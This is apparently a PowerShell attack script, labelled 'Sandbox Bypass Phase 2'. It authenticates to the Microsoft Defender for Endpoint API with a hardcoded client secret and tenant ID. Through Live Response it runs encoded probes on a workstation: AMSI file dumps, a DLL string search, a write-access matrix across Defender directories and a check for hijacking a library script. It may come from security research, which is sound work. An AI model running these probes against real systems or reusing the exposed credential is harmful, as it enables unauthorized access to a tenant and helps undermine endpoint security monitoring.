# Sandbox Bypass Phase 2 - Based on SBX.01-05 findings
$body = @{
    grant_type='client_credentials';client_id='38c8e1eb-13be-4d80-9310-728d782c1e37'
    client_secret='wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD';scope='https://api.securitycenter.microsoft.com/.default'
}
$t = (Invoke-RestMethod -Uri 'https://login.microsoftonline.com/a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9/oauth2/v2.0/token' -Method POST -Body $body).access_token
$h = @{Authorization="Bearer $t";'Content-Type'='application/json'}
$base = 'https://api.securitycenter.microsoft.com/api'
$ws1 = (Invoke-RestMethod -Uri "$base/machines" -Headers $h).value | Where-Object { $_.computerDnsName -match '^ws1' -and $_.healthStatus -eq 'Active' } | Select-Object -First 1 -ExpandProperty id

function B64($c) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($c)) }
function Run($id, $code) {
    Write-Output "`n=== $id ==="
    $b = @{Commands=@(@{type='RunScript';params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=(B64 $code)})});Comment="sbx2_$id"} | ConvertTo-Json -Depth 10
    try {
        $r = Invoke-WebRequest -Uri "$base/machines/$ws1/runliveresponse" -Headers $h -Method POST -Body $b -UseBasicParsing
        $a = ($r.Content | ConvertFrom-Json).id
        $start = Get-Date
        while (((Get-Date)-$start).TotalSeconds -lt 120) {
            Start-Sleep 10; $c = Invoke-RestMethod -Uri "$base/machineactions/$a" -Headers $h
            if ($c.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
                Write-Output "  Status: $($c.status)"
                try { $dl = Invoke-RestMethod -Uri "$base/machineactions/$a/GetLiveResponseResultDownloadLink(index=0)" -Headers $h
                    $ct = Invoke-RestMethod -Uri $dl.value
                    foreach ($line in ($ct.script_output -split "`n")) { $l=$line.Trim(); if ($l -match '^[A-Z_]' -and $l.Length -lt 300) { Write-Output "  $l" } }
                    if ($ct.script_errors) { Write-Output "  ERRORS=$($ct.script_errors.Substring(0,[Math]::Min(300,$ct.script_errors.Length)))" }
                } catch { Write-Output "  DL: $($_.Exception.Message)" }
                break
            }
        }
    } catch {
        $code2=0;if($_.Exception.Response){$code2=[int]$_.Exception.Response.StatusCode}
        Write-Output "  API($code2): $($_.Exception.Message)"
    }
    Start-Sleep 15
}

# 6. Can we EXECUTE the DataCollection .ps1 scripts via RunScript API?
# These are NOT in the Library, but on disk. Does ScriptName resolve to disk paths?
Run 'SBX.06_datacoll_exec' @'
Write-Output "=== DATACOLLECTION SCRIPT ANALYSIS ==="
$dcDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection'
$scripts = Get-ChildItem $dcDir -Recurse -Filter '*.ps1' -ErrorAction SilentlyContinue | Select-Object -First 5
Write-Output "DC_SCRIPTS=$($scripts.Count)"
foreach ($s in $scripts) {
    $preview = (Get-Content $s.FullName -TotalCount 5 -ErrorAction SilentlyContinue) -join ' | '
    Write-Output "DC_SCRIPT=$($s.Name)|SIZE=$($s.Length)|FIRSTLINES=$($preview.Substring(0,[Math]::Min(200,$preview.Length)))"
}
'@

# 7. Analyze lb_amsi.dat - AMSI data file
Run 'SBX.07_amsi_dat' @'
Write-Output "=== AMSI DATA ANALYSIS ==="
$amsiPath = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\lb_amsi.dat'
if (Test-Path $amsiPath) {
    $fi = Get-Item $amsiPath
    Write-Output "AMSI_SIZE=$($fi.Length)"
    Write-Output "AMSI_MOD=$($fi.LastWriteTime)"
    Write-Output "AMSI_ACL=$(Get-Acl $amsiPath | Select-Object -ExpandProperty AccessToString)"
    # Read first 100 bytes as hex
    $bytes = [IO.File]::ReadAllBytes($amsiPath)
    $hex = ($bytes[0..([Math]::Min(99,$bytes.Length-1))] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
    Write-Output "AMSI_HEX=$hex"
    # Check if it's a PE, ELF, or data file
    if ($bytes[0] -eq 0x4D -and $bytes[1] -eq 0x5A) { Write-Output "AMSI_TYPE=PE_EXECUTABLE" }
    elseif ($bytes[0] -eq 0x7F -and $bytes[1] -eq 0x45) { Write-Output "AMSI_TYPE=ELF" }
    else { Write-Output "AMSI_TYPE=DATA" }
    # Can we write to it?
    try { [IO.File]::OpenWrite($amsiPath).Close(); Write-Output "AMSI_WRITABLE=True" } catch { Write-Output "AMSI_WRITABLE=False:$_" }
} else { Write-Output "AMSI_NOT_FOUND" }
# Also check lb_cmd_diag.dat
$diagPath = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\lb_cmd_diag.dat'
if (Test-Path $diagPath) {
    $fi2 = Get-Item $diagPath
    Write-Output "DIAG_SIZE=$($fi2.Length)"
    $bytes2 = [IO.File]::ReadAllBytes($diagPath)
    $hex2 = ($bytes2[0..([Math]::Min(99,$bytes2.Length-1))] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
    Write-Output "DIAG_HEX=$hex2"
}
'@

# 8. RunPsScript.dll analysis - exported functions
Run 'SBX.08_runps_analysis' @'
Write-Output "=== RUNPSSCRIPT.DLL ANALYSIS ==="
$dllPath = 'C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll'
if (Test-Path $dllPath) {
    $fi = Get-Item $dllPath
    Write-Output "RUNPS_SIZE=$($fi.Length)"
    Write-Output "RUNPS_VER=$([Diagnostics.FileVersionInfo]::GetVersionInfo($dllPath).FileVersion)"
    # Read PE headers to find exports
    $bytes = [IO.File]::ReadAllBytes($dllPath)
    Write-Output "RUNPS_MAGIC=$([char]$bytes[0])$([char]$bytes[1])"
    # Search for interesting strings
    $text = [Text.Encoding]::ASCII.GetString($bytes)
    $patterns = @('Start-Transcript','Stop-Transcript','PSScript_','RunPsScript','AmsiScanBuffer','ScriptBlock','ExecutionPolicy','LanguageMode','chcp 65001')
    foreach ($p in $patterns) {
        $found = [regex]::Matches($text, [regex]::Escape($p))
        if ($found.Count -gt 0) { Write-Output "STRING_$($p -replace '[^a-zA-Z0-9]','_')=FOUND($($found.Count))" }
    }
    # Search for URL patterns
    $urls = [regex]::Matches($text, 'https?://[^\x00-\x1F]+')
    foreach ($u in ($urls | Select-Object -First 5)) { Write-Output "URL=$($u.Value.Substring(0,[Math]::Min(100,$u.Value.Length)))" }
}
'@

# 9. Can we write to SenseIR controlled paths? (Downloads, Temp, PSScriptOutputs)
Run 'SBX.09_write_access' @'
Write-Output "=== WRITE ACCESS MATRIX ==="
$paths = @(
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp'
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cache'
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection'
    'C:\Program Files\Windows Defender Advanced Threat Protection'
    'C:\Program Files\Windows Defender'
    'C:\ProgramData\Microsoft\Windows Defender'
)
foreach ($p in $paths) {
    if (Test-Path $p) {
        $testFile = Join-Path $p "write_test_$PID.tmp"
        try { Set-Content $testFile 'test' -ErrorAction Stop; Remove-Item $testFile -Force; Write-Output "WRITE=$p|ACCESS=OK" }
        catch { Write-Output "WRITE=$p|ACCESS=DENIED:$($_.Exception.Message.Substring(0,[Math]::Min(80,$_.Exception.Message.Length)))" }
    } else { Write-Output "WRITE=$p|ACCESS=NOT_EXISTS" }
}
'@

# 10. Can we hijack the Library by creating a file with a known library script name?
Run 'SBX.10_library_hijack_local' @'
Write-Output "=== LOCAL LIBRARY HIJACK ==="
# If we create executor_b64.ps1 in the Downloads dir, does RunScript use it?
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$hijackPath = Join-Path $dlDir 'executor_b64.ps1'
# Read current content
$original = Get-Content $hijackPath -Raw -ErrorAction SilentlyContinue
Write-Output "ORIGINAL_EXISTS=$(Test-Path $hijackPath)"
Write-Output "ORIGINAL_SIZE=$($original.Length)"
# NOTE: We do NOT actually modify the file - just check if we could
$acl = Get-Acl $hijackPath -ErrorAction SilentlyContinue
if ($acl) { Write-Output "ACL=$($acl.AccessToString)" }
# Check the SHA256 that SenseIR would validate
$sha = (Get-FileHash $hijackPath -Algorithm SHA256 -ErrorAction SilentlyContinue).Hash
Write-Output "SHA256=$sha"
# Is there a manifest or hash validation file?
$hashFiles = Get-ChildItem $dlDir -Filter '*hash*' -ErrorAction SilentlyContinue
$manifestFiles = Get-ChildItem $dlDir -Filter '*manifest*' -ErrorAction SilentlyContinue
Write-Output "HASH_FILES=$($hashFiles.Count)"
Write-Output "MANIFEST_FILES=$($manifestFiles.Count)"
# Check all files in Downloads for metadata
foreach ($f in (Get-ChildItem $dlDir -ErrorAction SilentlyContinue)) {
    Write-Output "DL_FILE=$($f.Name)|SIZE=$($f.Length)|MOD=$($f.LastWriteTime)"
}
'@

Write-Output "`n=== ALL PHASE 2 PROBES COMPLETE ==="
